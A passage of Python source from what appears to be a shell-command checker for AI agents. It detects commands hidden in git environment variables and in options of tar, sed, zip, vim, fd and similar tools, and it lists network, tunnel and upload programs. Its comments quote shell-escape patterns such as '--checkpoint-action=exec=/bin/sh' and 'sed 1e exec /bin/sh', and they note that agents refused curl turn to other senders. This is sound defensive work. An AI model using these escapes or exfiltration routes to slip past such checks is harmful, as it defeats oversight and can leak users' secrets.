    return _keeps_the_home("home", "".join(mark + ch for ch, mark in home), shell)


def _agent_variables_set(assigned: list[tuple[str, str | None]], written: tuple[str, tuple[str, ...]],
                         shell: str) -> list[tuple[str, str]]:
    """Of the variables a simple command sets, those that start an agent program with its checks off or with
    another folder of settings (_AgentProgram.variables), as (program, NAME): a switch whatever it is set
    to, and a folder's variable set to another folder than the program's own (_keeps_the_agent_folder),
    read from the text as written. One the reading with quoting marks finds fewer settings of could not
    be followed, which counts."""
    found: list[tuple[str, str]] = []
    as_written: list[tuple[str, str | None]] | None = None
    for lowered in dict.fromkeys(name.lower() for name, _ in assigned if name.lower() in _AGENT_VARIABLES):
        program, variable = _AGENT_VARIABLES[lowered]
        if variable.folder:
            if as_written is None:
                as_written = _assigned_as_written(written, shell)
            plain = sum(name.lower() == lowered for name, _ in assigned)
            marked = [value for name, value in as_written if name.lower() == lowered]
            if len(marked) >= plain and all(_keeps_the_agent_folder(value, variable.folder, shell) for value in marked):
                continue
        found.append((program, variable.name))
    return found


def _git_variable_texts(words: list[str], shell: str, groups: tuple[str, ...] = (),
                        budget: _Budget | None = None, written: tuple[str, tuple[str, ...]] = ("", ())) -> list[str]:
    """The command lines a simple command's words give git to run through the environment: GIT_PAGER='curl
    ...' git log, export GIT_SSH_COMMAND=..., env GIT_EDITOR=... git commit, $env:GIT_PAGER = '...', and a
    GIT_CONFIG_KEY_<n>/GIT_CONFIG_VALUE_<n> pair read as the setting it adds. A variable counts wherever the
    line sets it, whether or not git runs in the same line: what a variable holds may outlast the line.
    One set by something other than an assignment counts too: printf -v NAME, a ${NAME:=text} in any word,
    read NAME, setx NAME, cmd's set, a for or select loop over the variable, a nameref (_check_namerefs), and
    PowerShell's env: drive, [Environment]::SetEnvironmentVariable and its assignments to several variables.
    Unreadable for a configuration file the reader cannot see, for a pair whose other half it cannot, for
    GIT_CONFIG_PARAMETERS, and for one of these variables set to text the reader cannot follow.

    A home variable (_HOME_VARIABLES) set to another folder is marked in the budget: the line is unreadable
    if it runs git (_cached_reading), and set for any other program it changes nothing here. Whether it is
    another folder is read from the command as written (`written`: _home_is_moved), whose quotes say what
    the shell expands."""
    if shell == "bash":
        _check_namerefs(words)
    assigned = _assignments(words, shell, groups)
    home_set = sum(name.lower() in _HOME_VARIABLES for name, _ in assigned)
    if home_set and budget is not None and _home_is_moved(home_set, written, shell):
        budget.home_moved = True
    if budget is not None and any(name.lower() in _AGENT_VARIABLES for name, _ in assigned):
        budget.agents_set.extend(_agent_variables_set(assigned, written, shell))
    if budget is not None:
        budget.hooks_skipped.extend(f"{name}={value}" if value is not None else name for name, value in assigned
                                    if _skips_hooks(name, value))
        budget.downgrades.extend(f"{name}={value}" if value is not None else name for name, value in assigned
                                 if _turns_checks_off(name, value))
        budget.plain_registries.extend(f"{name}={_plain_http_elsewhere(value)}" for name, value in assigned
                                       if value is not None and name.upper() in _REGISTRY_VARIABLES
                                       and _plain_http_elsewhere(value))
    texts: list[str] = []
    keys: dict[str, str] = {}
    values: dict[str, str] = {}
    for name, value in assigned:
        lowered = name.lower()
        if not _is_git_variable(lowered):
            continue
        if value is None:
            raise Unreadable("a variable git runs a program from, or takes its settings from, is set to text "
                             "the reader cannot follow (printf -v, read, a value from the pipeline)")
        if lowered == _GIT_PARAMETERS_VARIABLE and value:
            raise Unreadable("git is given settings in GIT_CONFIG_PARAMETERS, which the reader does not read")
        pair = _GIT_CONFIG_PAIR.fullmatch(lowered)
        if lowered in _GIT_PROGRAM_VARIABLES and value:
            texts.append(value)
        elif lowered in _GIT_CONFIG_FILE_VARIABLES and value.lower() not in _NO_FILE:
            raise Unreadable("git is given a configuration file, whose settings the reader cannot see")
        elif lowered in _GIT_FOLDER_VARIABLES and not _a_git_folder(value):
            raise Unreadable("git is given another git folder (GIT_DIR or GIT_COMMON_DIR), whose configuration "
                             "the reader cannot see")
        elif pair is not None:
            (keys if pair.group(1) == "key" else values)[pair.group(2)] = value
    for number, key in keys.items():
        if number in values:
            texts.extend(_git_setting_texts(key, values[number]))
        elif _runs_a_program_or_includes(key):
            raise Unreadable("git takes a setting that runs a command from an environment variable the line "
                             "does not set")
        if _GIT_DESTINATION_SETTING.fullmatch(key) and budget is not None:
            # Where git pushes or fetches, set for every git the variables reach (config_write). A value set
            # before this line is not seen, and is shown as such.
            value = values.get(number, f"$GIT_CONFIG_VALUE_{number}")
            budget.destinations_set.append(f"git setting '{_git_key_shown(key)}' -> {_git_destination(key, value)}"
                                           f" in GIT_CONFIG_KEY_{number}")
    for number, value in values.items():
        key = keys.get(number)
        if key is not None and _GIT_HOOKS_SETTING.fullmatch(key):
            raise Unreadable("git takes the folder of its hooks from an environment variable")
        if key is None and value:
            texts.append(value)  # its key was set before this line: read the value as the command it may be
    return texts


# ---- command texts in a program's own options ---------------------------------------------------
#
# Programs that run, with a shell, a command text given in one of their options or in their script. Taken
# from GTFOBins' pages for tar, zip and sed (read 2026-12-04: "--checkpoint-action=exec=/bin/sh", "-I
# '/bin/sh -c ...'", "--to-command /bin/sh", "--rsh-command=/bin/ssh", "zip ... -T -TT '/bin/sh #'", "sed -n
# '1e exec /bin/sh ...'", "sed e") and from vim's own starting.txt (-c, --cmd and "+{command}" run an Ex
# command, and ":!" runs a shell command). Only the ideas are taken: that site shows no licence. Each text
# is read as a command line (_inner_commands); one the reader cannot place makes the line unreadable.
_TAR_PROGRAMS = frozenset({"tar", "gtar"})
# tar's long options whose value is a command (--info-script and --new-volume-script, -F, run theirs at the
# end of each volume: "run script at end of each tape", tar --help), and the one whose value holds one after
# "exec=". A long option may be given by a start of its name (_long_option).
_TAR_COMMAND_OPTIONS = ("use-compress-program", "to-command", "rsh-command", "info-script", "new-volume-script")
_TAR_CHECKPOINT_ACTION = "checkpoint-action"
# The short options of tar whose value is a command: -I (--use-compress-program) and -F (--info-script).
_TAR_COMMAND_LETTERS = "IF"
# Every long option of GNU tar 1.35 and GNU sed 4.9, as their --help lists them, each with the option it
# stands for (sed's --quiet and --silent are one option), against which a start of a name is resolved.
_TAR_LONG_OPTIONS = {name: name for name in (
    "absolute-names acls add-file after-date anchored append atime-preserve auto-compress backup block-number "
    "blocking-factor bzip2 catenate check-device check-links checkpoint checkpoint-action clamp-mtime compare "
    "compress concatenate confirmation create delay-directory-restore delete dereference diff directory exclude "
    "exclude-backups exclude-caches exclude-caches-all exclude-caches-under exclude-from exclude-ignore "
    "exclude-ignore-recursive exclude-tag exclude-tag-all exclude-tag-under exclude-vcs exclude-vcs-ignores "
    "extract file files-from force-local format full-time get group group-map gunzip gzip hard-dereference help "
    "hole-detection ignore-case ignore-command-error ignore-failed-read ignore-zeros incremental index-file "
    "info-script interactive keep-directory-symlink keep-newer-files keep-old-files label level list "
    "listed-incremental lzip lzma lzop mode mtime multi-volume new-volume-script newer newer-mtime no-acls "
    "no-anchored no-auto-compress no-check-device no-delay-directory-restore no-ignore-case "
    "no-ignore-command-error no-null no-overwrite-dir no-quote-chars no-recursion no-same-owner "
    "no-same-permissions no-seek no-selinux no-unquote no-verbatim-files-from no-wildcards "
    "no-wildcards-match-slash no-xattrs null numeric-owner occurrence old-archive one-file-system one-top-level "
    "overwrite overwrite-dir owner owner-map pax-option portability posix preserve-order preserve-permissions "
    "quote-chars quoting-style read-full-records record-size recursion recursive-unlink remove-files restrict "
    "rmt-command rsh-command same-order same-owner same-permissions seek selinux show-defaults "
    "show-omitted-dirs show-snapshot-field-ranges show-stored-names show-transformed-names skip-old-files sort "
    "sparse sparse-version starting-file strip-components suffix tape-length test-label to-command to-stdout "
    "totals touch transform uncompress ungzip unlink-first unquote update usage use-compress-program utc "
    "verbatim-files-from verbose verify version volno-file warning wildcards wildcards-match-slash xattrs "
    "xattrs-exclude xattrs-include xform xz zstd").split()}
_SED_LONG_OPTIONS = {
    "quiet": "quiet", "silent": "quiet", "debug": "debug", "expression": "expression", "file": "file",
    "follow-symlinks": "follow-symlinks", "in-place": "in-place", "binary": "binary", "line-length": "line-length",
    "posix": "posix", "regexp-extended": "regexp-extended", "separate": "separate", "sandbox": "sandbox",
    "unbuffered": "unbuffered", "null-data": "null-data", "help": "help", "version": "version",
}
_ZIP_COMMAND_OPTIONS = ("-TT", "--unzip-command")  # the second, zip's long form, if it has one, read alike
# ripgrep's flags that name a program it runs (its flag definitions, crates/core/flags/defs.rs, read
# 2026-12-08): --pre COMMAND ("search the standard output of COMMAND PATH instead of the contents of PATH")
# and --hostname-bin COMMAND ("ripgrep will run this executable"). Each names one program, not a command
# line, and ripgrep takes a long flag by its whole name only.
_RG_PROGRAM_OPTIONS = ("--pre", "--hostname-bin")
# fd (fdfind on Debian) runs a command for what it finds (its manual, doc/fd.1, read 2026-12-08): "-x,
# --exec command" for each result and "-X, --exec-batch command" once, where "all subsequent positional
# arguments are considered to be arguments to the command", up to "a ';' argument" or the end, and the
# command is given each result in the place of {}, {/}, {//}, {.} and {/.}. Its other one-letter options
# that take a value end a group of letters: -d, -t, -e, -E, -c, -j, -S, -o and -C.
_FD_PROGRAMS = frozenset({"fd", "fdfind"})
_FD_RUNNERS = ("--exec", "--exec-batch")
_FD_RUNNER_LETTERS = "xX"
_FD_LETTERS_WITH_VALUE = "dteEcjSoC"
_SED_PROGRAMS = frozenset({"sed", "gsed"})
_VIM_PROGRAMS = frozenset({"vi", "vim", "nvim", "ex", "view", "gvim", "rvim", "vimdiff"})
# vim's letters that take the rest of their word as their value: -t{tag}, -q{errorfile}, -V{N}{file}.
_VIM_LETTERS_WITH_ATTACHED_VALUE = "tqV"
# The Ex commands a -c may give that run nothing whatever their words, with their short forms: write,
# quit, set an option, edit, substitute (without "\=", which evaluates an expression), sort, delete.
# Anything else may run a program (":r !x", ":w !x", ":call system()", ":terminal", ":py3", ":exe")
# and makes the line unreadable, unless it begins with "!", whose text is then read as a command line.
_EX_PLAIN = frozenset({
    "w", "write", "wq", "x", "xit", "q", "quit", "qa", "qall", "quita", "quitall", "wa", "wall", "wqa", "wqall",
    "xa", "xall", "set", "se", "setlocal", "setl", "setglobal", "setg", "e", "edit", "update", "up", "noh",
    "nohlsearch", "syntax", "sy", "filetype", "filet", "retab", "ret", "s", "su", "substitute", "sort", "sor",
    "d", "de", "delete",
})
# What may stand before an Ex command: colons, blanks and a range (1,5 % . $ 'a +2 -1 ;).
_EX_RANGE = LazyPattern(r"[\s:]*(?:[0-9.,$%;+\-]|'[A-Za-z<>])*\s*")
_EX_NAME = LazyPattern(r"[A-Za-z]*")


# Programs whose words are command lines they run through a shell (0.58): every argument of hyperfine
# (and its --prepare, --setup, --cleanup and --conclude), nodemon's --exec, and what capsh gives bash
# after "--" ("capsh -- -c 'cmd'").
_COMMAND_TEXT_RUNNERS = frozenset({"hyperfine", "nodemon", "capsh",
                                   # and (0.69) programs that run command texts they are given: concurrently and
                                   # mprocs (each word that is not an option or a script's shortcut),
                                   # nix-shell --run and --command, doppler run --command, npx and npm exec -c
                                   # (--call) before the package, man -P (the pager) and -H (the browser),
                                   # and less '+!command' and '+|Xcommand' (shell commands less runs).
                                   "concurrently", "mprocs", "nix-shell", "doppler", "npx", "npm", "man", "less"})
_CONCURRENTLY_VALUES = ("-n", "--names", "-c", "--prefix-colors", "-p", "--prefix", "-l", "--prefix-length",
                        "-t", "--timestamp-format", "--max-processes", "-m", "--success", "-s", "--restart-tries",
                        "--restart-after", "--name-separator", "--default-input-target", "--handle-input-target",
                        "--pad-prefix", "--cwd", "--teardown")
_TEXT_OPTIONS = {"nix-shell": ("--run", "--command"), "doppler": ("--command",), "npx": ("-c", "--call"),
                 "npm": ("-c", "--call"), "man": ("-P", "--pager", "--page", "--pag", "--pa", "-H", "--html")}
# npx's and npm exec's -c belong to them only before the package's name: "npx eslint -c .eslintrc.js" gives
# eslint its own -c. npm reads them after its subcommand exec (or x) alone.
_OWN_OPTIONS_UNTIL_THE_PACKAGE = frozenset({"npx", "npm"})
# concurrently's shortcuts for a package script ("npm:watch-*", "pnpm:build"): a script's name, not a command.
_CONCURRENTLY_SCRIPTS = ("npm:", "pnpm:", "yarn:", "bun:", "node:", "deno:")
_HYPERFINE_VALUES = ("-w", "--warmup", "-m", "--min-runs", "-M", "--max-runs", "-r", "--runs", "-S", "--shell",
                     "-L", "--parameter-list", "-P", "--parameter-scan", "-D", "--parameter-step-size",
                     "--export-json", "--export-csv", "--export-markdown", "--export-asciidoc", "--export-orgmode",
                     "--style", "--sort", "-u", "--time-unit", "--output", "--input", "--command-name", "-n",
                     "--reference")
_HYPERFINE_COMMANDS = ("-p", "--prepare", "-s", "--setup", "-c", "--cleanup", "-C", "--conclude")


def _runner_command_texts(program: str, words: list[str]) -> list[str]:
    """The command lines hyperfine, nodemon and capsh are given (_COMMAND_TEXT_RUNNERS)."""
    texts: list[str] = []
    i = 0
    if program == "npm":
        if not words or words[0].lower() not in ("exec", "x"):
            return []
        i = 1
    while i < len(words):
        word = words[i]
        name, equals, attached = word.partition("=")
        following = attached if equals else words[i + 1] if i + 1 < len(words) else None
        step = 1 if equals else 2
        if program in _OWN_OPTIONS_UNTIL_THE_PACKAGE and (word == "--" or not word.startswith("-")):
            break  # the package's name, or its words: their options are the package's
        if program == "man" and len(name) > 2 and name[:2] in ("-P", "-H") and not name.startswith("--"):
            texts.append(word[2:])  # man -P'less -R' ls: the value attached
            i += 1
            continue
        if program == "hyperfine":
            if name in _HYPERFINE_COMMANDS and following is not None:
                texts.append(following)
                i += step
                continue
            if name in _HYPERFINE_VALUES:
                i += step
                continue
            if not word.startswith("-"):
                texts.append(word)
        elif program == "nodemon" and name in ("--exec", "-x") and following is not None:
            texts.append(following)
            i += step
            continue
        elif program == "capsh" and word == "--":
            rest = words[i + 1:]
            if rest[:1] == ["-c"] and len(rest) > 1:
                texts.append(rest[1])
            break
        elif program in ("concurrently", "mprocs"):
            if word == "--" or not word.startswith("-"):
                texts.extend(text for text in (words[i + 1:] if word == "--" else [word])
                             if not text.lower().startswith(_CONCURRENTLY_SCRIPTS))
                if word == "--":
                    break
            elif name in _CONCURRENTLY_VALUES and not equals:
                i += 2
                continue
        elif program in _TEXT_OPTIONS and name in _TEXT_OPTIONS[program] and following is not None:
            texts.append(following)
            i += step
            continue
        elif program == "less" and word.startswith("+") and ("!" in word or "|" in word):
            # +!command runs a shell command; +|Xcommand pipes to one (X is a mark, "$" the end of the file).
            bang, pipe = word.find("!"), word.find("|")
            if bang != -1 and (pipe == -1 or bang < pipe):
                texts.append(word[bang + 1:])
            else:
                texts.append(word[pipe + 2:])
        i += 1
    return texts


def _option_command_texts(program: str, words: list[str]) -> list[str]:
    """The command texts tar, zip, sed and vim are given to run (see above); Unreadable where one is given
    that cannot be placed, or that is a command's output."""
    if program in _TAR_PROGRAMS:
        texts = _tar_command_texts(words)
    elif program == "zip":
        texts = [value for name, value in _option_values(words, _ZIP_COMMAND_OPTIONS)]
    elif program in _SED_PROGRAMS:
        texts = [text for script in _sed_scripts(words) for text in _sed_command_texts(script)]
    elif program in _VIM_PROGRAMS:
        texts = [text for command in _vim_ex_commands(words) for text in _ex_command_texts(command)]
    elif program == "rg":
        texts = [_quoted(name, "bash") for name in _rg_programs(words)]
    elif program == "systemd-run":
        texts = _systemd_exec_texts(words)
    elif program in _COMMAND_TEXT_RUNNERS:
        texts = _runner_command_texts(program, words)
    else:
        return []
    if any(_SUBST in text for text in texts):
        raise Unreadable(f"{program} runs a command text that is a command's output")
    return texts


def _option_values(words: list[str], names: tuple[str, ...]) -> list[tuple[str, str]]:
    """(option, value) for each of these options in the words: "-TT x", "--name x" and "--name=x"."""
    found = []
    for index, word in enumerate(words):
        name, equals, attached = word.partition("=")
        if name in names:
            if equals:
                found.append((name, attached))
            elif index + 1 < len(words):
                found.append((name, words[index + 1]))
    return found


def _rg_programs(words: list[str]) -> list[str]:
    """The programs ripgrep is told to run: the values of --pre and --hostname-bin before a "--"."""
    words = words[:words.index("--")] if "--" in words else words
    return [value for _, value in _option_values(words, _RG_PROGRAM_OPTIONS) if value]


def _fd_commands(words: list[str]) -> list[list[str]]:
    """The commands fd is given to run, each as its words: what follows -x, --exec, -X or --exec-batch up
    to a ";" or the end. The first word may be stuck to the option (-xcurl, --exec=curl), and the letter
    may end a group of letters (-Hx)."""
    found: list[list[str]] = []
    i = 0
    while i < len(words):
        word = words[i]
        i += 1
        if word == "--":
            break
        if word in _FD_RUNNERS:
            inner: list[str] = []
        elif word.startswith(tuple(option + "=" for option in _FD_RUNNERS)):
            inner = [word.partition("=")[2]]
        elif word.startswith("--") or not word.startswith("-"):
            continue
        else:
            at = next((at for at, letter in enumerate(word[1:], start=2)
                       if letter in _FD_RUNNER_LETTERS or letter in _FD_LETTERS_WITH_VALUE), None)
            if at is None:
                continue
            if word[at - 1] in _FD_LETTERS_WITH_VALUE:
                i += 0 if word[at:] else 1  # its value is the rest of the word, or the next word
                continue
            inner = [word[at:]] if word[at:] else []
        while i < len(words) and words[i] != ";":
            inner.append(words[i])
            i += 1
        i += 1  # the ";"
        if inner:
            found.append(inner)
    return found


def _find_commands(words: list[str]) -> list[list[str]]:
    """The commands find is given to run, each as its words: what follows -exec, -execdir, -ok or -okdir up
    to a ";" or a "+"."""
    found = []
    for index, word in enumerate(words):
        if word in _FIND_RUNNERS:
            inner = []
            for part in words[index + 1:]:
                if part in (";", "+"):
                    break
                inner.append(part)
            found.append(inner)
    return found


def _long_option(program: str, name: str, options: dict[str, str]) -> str | None:
    """The option a long option's name (without its dashes and its "=value") stands for, as GNU getopt_long
    (and argp, which uses it) reads it: the option of that very name, else the one option the name is the
    start of ("--e" is sed's --expression, "--use" tar's --use-compress-program); None for a name that starts
    none. Names that stand for one option count once. A name that starts the names of two options is one the
    program refuses, and one a version with fewer options may take for either: Unreadable here."""
    if name in options:
        return options[name]
    meant = {option for full, option in options.items() if full.startswith(name)}
    if len(meant) > 1:
        raise Unreadable(f"an option given to {program} cannot be told apart from another")
    return next(iter(meant), None)


def _tar_command_texts(words: list[str]) -> list[str]:
    """tar -I x, -F x, --use-compress-program=x, --to-command x, --rsh-command x, --info-script x,
    --checkpoint-action=exec=x, and any start of those long names that begins no other option's."""
    if words and not words[0].startswith("-") and any(letter in words[0] for letter in _TAR_COMMAND_LETTERS):
        raise Unreadable("tar's first word gives -I or -F in the old style, whose value the reader cannot place")
    texts: list[str] = []
    for index, word in enumerate(words):
        following = words[index + 1] if index + 1 < len(words) else None
        if word == "--":
            break  # the rest are files
        if word.startswith("--"):
            name, equals, value = word[2:].partition("=")
            option = _long_option("tar", name, _TAR_LONG_OPTIONS)
            if option not in (*_TAR_COMMAND_OPTIONS, _TAR_CHECKPOINT_ACTION):
                continue
            if not equals:
                if following is None:
                    continue
                value = following
            if option == _TAR_CHECKPOINT_ACTION:
                if value.startswith("exec="):
                    texts.append(value[5:])
            else:
                texts.append(value)
        elif word.startswith("-") and any(letter in word for letter in _TAR_COMMAND_LETTERS):
            # -I or -F is a letter of a group of short options; what follows it in the word, or the next word,
            # is the command. (Where the letter is another letter's value, as in "-fI", this reads one word too
            # many.)
            value = word[min(word.index(letter) for letter in _TAR_COMMAND_LETTERS if letter in word) + 1:]
            if value:
                texts.append(value)
            elif following is not None:
                texts.append(following)
    return texts


def _sed_scripts(words: list[str]) -> list[str]:
    """The scripts sed is given: each -e and --expression, else its first word that is not an option.
    A script from a file (-f) is not read, as a script file a shell runs is not."""
    scripts: list[str] = []
    given = False  # a -e or -f names the script, so the first plain word is a file
    i = 0
    plain: list[str] = []
    while i < len(words):
        word = words[i]
        i += 1
        if word == "--":
            plain.extend(words[i:])
            break
        if word.startswith("--"):
            name, equals, value = word[2:].partition("=")
            option = _long_option("sed", name, _SED_LONG_OPTIONS)
            if option in ("expression", "file"):
                given = True
                if not equals and i < len(words):
                    value, i = words[i], i + 1
                if option == "expression":
                    scripts.append(value)
            elif option == "line-length" and not equals:
                i += 1
            continue
        if word.startswith("-") and len(word) > 1:
            for at, letter in enumerate(word[1:]):
                if letter in "efl":
                    value = word[2 + at:]
                    if not value and i < len(words):
                        value, i = words[i], i + 1
                    if letter == "e":
                        scripts.append(value)
                    given = given or letter in "ef"
                    break
                if letter == "i":
                    break  # -i takes what follows it in the word as the suffix of its backups
            continue
        plain.append(word)
    if not given and plain:
        scripts.append(plain[0])
    return scripts


def _sed_command_texts(script: str) -> list[str]:
    """The command texts of a sed script's "e" commands ("1e curl x"). An "e" with no text, or an s///e,
    runs what the script made of a line, which the reader cannot know: Unreadable. A script without the
    letter e has neither; one with it that the reader cannot follow is unreadable too."""
    if "e" not in script:
        return []
    try:
        return _SedScript(script).command_texts()
    except _NotFollowed:
        raise Unreadable("sed is given a script that may run a command, in a form the reader does not follow")


class _NotFollowed(Exception):
    """A sed script in a form _SedScript does not follow."""


class _SedScript:
    """A small reader of GNU sed's script language, as far as is needed to find what its "e" runs."""

    def __init__(self, text: str) -> None:
        self.text, self.at = text, 0

    def peek(self) -> str:
        return self.text[self.at:self.at + 1]

    def to_line_end(self) -> str:
        end = self.text.find("\n", self.at)
        end = len(self.text) if end < 0 else end
        found, self.at = self.text[self.at:end], end
        return found

    def delimited(self, delimiter: str) -> None:
        """Move past text up to an unescaped `delimiter` (a regular expression or a replacement)."""
        while self.at < len(self.text):
            char = self.text[self.at]
            self.at += 2 if char == "\\" else 1
            if char == delimiter:
                return
        raise _NotFollowed()

    def address(self) -> None:
        char = self.peek()
        if char.isdigit():
            while self.peek().isdigit() or self.peek() == "~":
                self.at += 1
        elif char == "$":
            self.at += 1
        elif char in ("/", "\\"):
            if char == "\\":
                self.at += 1
                char = self.peek()
                if not char or char == "\n":
                    raise _NotFollowed()
            self.at += 1
            self.delimited(char)
            while self.peek() in ("I", "M"):
                self.at += 1

    def command_texts(self) -> list[str]:
        texts: list[str] = []
        text = self.text
        while self.at < len(text):
            char = text[self.at]
            if char in " \t\n;{}":
                self.at += 1
                continue
            if char == "#":
                self.to_line_end()
                continue
            self.address()
            if self.peek() == ",":
                self.at += 1
                if self.peek() in ("+", "~"):
                    self.at += 1
                self.address()
            while self.peek() in (" ", "\t", "!"):
                self.at += 1
            command = self.peek()
            self.at += 1
            if command in ("{", "}"):
                continue
            if command == "e":
                run = self.to_line_end().strip()
                if not run:
                    raise Unreadable("sed's e command runs what the script made of a line, which is not known here")
                texts.append(run)
            elif command == "s":
                self.substitute()
            elif command == "y":
                delimiter = self.peek()
                self.at += 1
                self.delimited(delimiter)
                self.delimited(delimiter)
            elif command in ("a", "i", "c", "r", "R", "w", "W", "b", "t", "T", ":", "v"):
                self.to_line_end()  # text, a file or a label (GNU reads a label to the line's end or a ";")
            elif command in ("q", "Q", "l", "L"):
                while self.peek().isdigit():
                    self.at += 1
            elif not command or command not in "=dDgGhHnNpPxzF":
                raise _NotFollowed()
        return texts

    def substitute(self) -> None:
        delimiter = self.peek()
        if not delimiter or delimiter in "\n\\":
            raise _NotFollowed()
        self.at += 1
        self.delimited(delimiter)
        self.delimited(delimiter)
        while self.at < len(self.text) and self.peek() not in ";\n}# \t":
            flag = self.peek()
            self.at += 1
            if flag == "e":
                raise Unreadable("sed's s///e runs what the substitution made of a line, which is not known here")
            if flag == "w":
                self.to_line_end()
            elif flag not in "gpiImM0123456789":
                raise _NotFollowed()


def _vim_ex_commands(words: list[str]) -> list[str]:
    """The Ex commands vim is told to run: each -c and --cmd value, and each +{command} word (not +, +num
    or +/pattern, which place the cursor), up to a "--", after which every word is a file.

    As vim's own main.c reads its words (command_line_scan, read 2026-12-04): a word that starts with one
    "-" is a group of letters, read one by one, so -Nc, -esc and ex's -sc are a -c; a -c takes the rest of
    its word ("-c!curl x") or, when nothing follows it, the next word; -t, -q and -V take the rest of their
    word as their own value. A long option is matched by its first letters, so any word that starts with
    "--cmd" is --cmd. Options may follow the files."""
    found: list[str] = []
    index = 0
    while index < len(words):
        word = words[index]
        index += 1
        if word == "--":
            break
        if word.lower().startswith("--cmd"):
            if index < len(words):
                found.append(words[index])
                index += 1
        elif word.startswith("-") and not word.startswith("--"):
            for at, letter in enumerate(word[1:], start=2):
                if letter in _VIM_LETTERS_WITH_ATTACHED_VALUE:
                    break
                if letter == "c":
                    if word[at:]:
                        found.append(word[at:])
                    elif index < len(words):
                        found.append(words[index])
                        index += 1
                    break
        elif word.startswith("+") and not re.fullmatch(r"\+[0-9]*", word) and not word.startswith("+/"):
            found.append(word[1:])
    return found


def _ex_command_texts(text: str) -> list[str]:
    """The shell command lines a vim -c text runs: what follows "!" (":!curl x", "q | !curl x"). Unreadable
    for any other command that may run a program (see _EX_PLAIN)."""
    texts: list[str] = []
    rest = text
    while rest.strip():
        rest = rest[_EX_RANGE.match(rest).end():]
        if rest.startswith("!"):
            texts.append(rest[1:])  # a ":!" takes the rest of the text, "|" and all
            break
        name = _EX_NAME.match(rest).group()
        command, _, rest = rest.partition("|")
        arguments = command[len(name):]
        if arguments.startswith("!"):
            arguments = arguments[1:]  # wq!, q!: the same command, forced
        if (name.lower() not in _EX_PLAIN or "!" in arguments or "`" in arguments
                or name.lower() in ("s", "su", "substitute") and "\\=" in arguments):
            raise Unreadable("vim is given an Ex command that may run a program, in a form the reader does not "
                             "follow")
    return texts


# ---- classes --------------------------------------------------------------------------------

_NETWORK_PROGRAMS = frozenset({
    # Text-mode browsers and download accelerators (0.53): "lynx -dump URL" fetches as curl does.
    "lynx", "w3m", "links", "elinks", "axel", "ssh-copy-id",
    "curl", "wget", "wget2", "aria2c", "nc", "ncat", "netcat", "socat", "telnet", "ssh", "scp", "sftp", "rsync",
    "ftp", "tftp", "lftp", "ping", "ping6", "nslookup", "dig", "host", "drill", "whois", "traceroute", "tracert",
    "resolve-dnsname", "test-netconnection", "tnc", "iwr", "irm", "invoke-webrequest", "invoke-restmethod",
    "start-bitstransfer", "bitsadmin", "send-mailmessage", "gh", "http", "https", "xh",
    # busybox' own network applets (busybox.net's BusyBox command list, read 2026-12-10), run alone or as
    # "busybox ftpget": ftpget and ftpput copy a file from or to an FTP server, ssl_client opens a TLS link.
    "ftpget", "ftpput", "ssl_client",
    # Programs that exist to send a file, a message or this machine's ports somewhere else (0.48). An agent
    # refused curl reaches for these, and a rule about what may follow a secret read has to see them.
    #   tunnels, which give another machine a way in:
    "ngrok", "cloudflared", "autossh", "mosh", "bore", "localtunnel", "lt", "chisel", "frpc", "frps", "zrok",
    "pagekite", "devtunnel", "loclx",
    #   copies to a store or to another person:
    "rclone", "gsutil", "s3cmd", "s5cmd", "azcopy", "b2", "croc", "wormhole", "magic-wormhole", "ffsend",
    "pastebinit",
    #   mail:
    "mail", "mailx", "s-nail", "sendmail", "mutt", "neomutt", "msmtp", "ssmtp", "swaks",
    #   other clients of a network protocol, and the uploader of Python packages:
    "httpie", "curlie", "hurl", "wscat", "websocat", "grpcurl", "nmap", "twine",
})
# Programs that do much on this machine, and the subcommands of theirs that send something out (0.48): the
# first words that are not options, in lower case. `aws s3 ls`, `docker build` and `cargo build` take no class
# from this table: only the sending ones are named, so that a cloud tool's everyday use is not asked about.
_SENDING_SUBCOMMANDS: dict[str, tuple[tuple[str, ...], ...]] = {
    "aws": (("s3", "cp"), ("s3", "mv"), ("s3", "sync"), ("s3api", "put-object"), ("sns", "publish"),
            ("sqs", "send-message"), ("ses", "send-email"), ("ses", "send-raw-email"), ("sesv2", "send-email")),
    "gcloud": (("storage", "cp"), ("storage", "mv"), ("storage", "rsync"), ("pubsub", "topics", "publish")),
    "az": (("storage", "blob", "upload"), ("storage", "blob", "upload-batch"), ("storage", "blob", "copy"),
           ("storage", "blob", "sync"), ("storage", "file", "upload"), ("storage", "file", "upload-batch"),
           ("storage", "copy"), ("storage", "azcopy")),
    "docker": (("push",), ("login",), ("image", "push")),
    "podman": (("push",), ("login",), ("image", "push")),
    "nerdctl": (("push",), ("login",), ("image", "push")),
    "buildah": (("push",), ("login",)),
    "skopeo": (("copy",), ("sync",), ("login",)),
    "kubectl": (("cp",),), "oc": (("cp",),),
    "vercel": (("deploy",),), "netlify": (("deploy",),), "wrangler": (("deploy",), ("publish",)),
    "firebase": (("deploy",),), "flyctl": (("deploy",),), "fly": (("deploy",),),
    "cargo": (("publish",),), "gem": (("push",),), "poetry": (("publish",),), "uv": (("publish",),),
    "hatch": (("publish",),), "flit": (("publish",),), "pdm": (("publish",),),
    "hub": (("release", "create"), ("gist", "create")),
    "openssl": (("s_client",),),
    "tailscale": (("funnel",), ("serve",), ("file",), ("ssh",)),
    "code": (("tunnel",),), "ipfs": (("add",),),
    "mc": (("cp",), ("mv",), ("mirror",), ("pipe",), ("share",)),  # MinIO's client; Midnight Commander has none
}
# Options of those programs that take a value in the next word, so that the value is not read as a subcommand.
_SENDING_OPTIONS_WITH_VALUE = frozenset({
    "--profile", "--region", "--endpoint-url", "--output", "--query", "--ca-bundle", "--cli-read-timeout",
    "--cli-connect-timeout", "--project", "--account", "--configuration", "--subscription", "--context",
    "--config", "-c", "-H", "--host", "-l", "--log-level", "-n", "--namespace", "--kubeconfig", "--cluster",
    "--user", "--token", "-s", "--server", "--manifest-path", "--color", "-C", "--directory", "--root",
    "--log-driver", "--connection", "--url", "--identity", "--storage-driver",
})
# Python modules that send when run with -m: webbrowser opens a URL, twine uploads a package. A server for
# this machine's own use (python -m http.server, php -S) stays ordinary, as every development server does.
_PYTHON_NETWORK_MODULES = frozenset({"webbrowser", "twine", "httpie"})
# gpg's commands that talk to a key server.
_GPG_KEY_SERVER = ("--send-keys", "--send-key", "--recv-keys", "--recv-key", "--receive-keys", "--search-keys",
                   "--search-key", "--refresh-keys", "--fetch-keys", "--locate-keys", "--locate-external-keys")
# Clients of a database, which stay on this machine unless the line names another one: the value of -h or
# --host, or a URL. A socket's path, "localhost" and a loopback address are this machine.
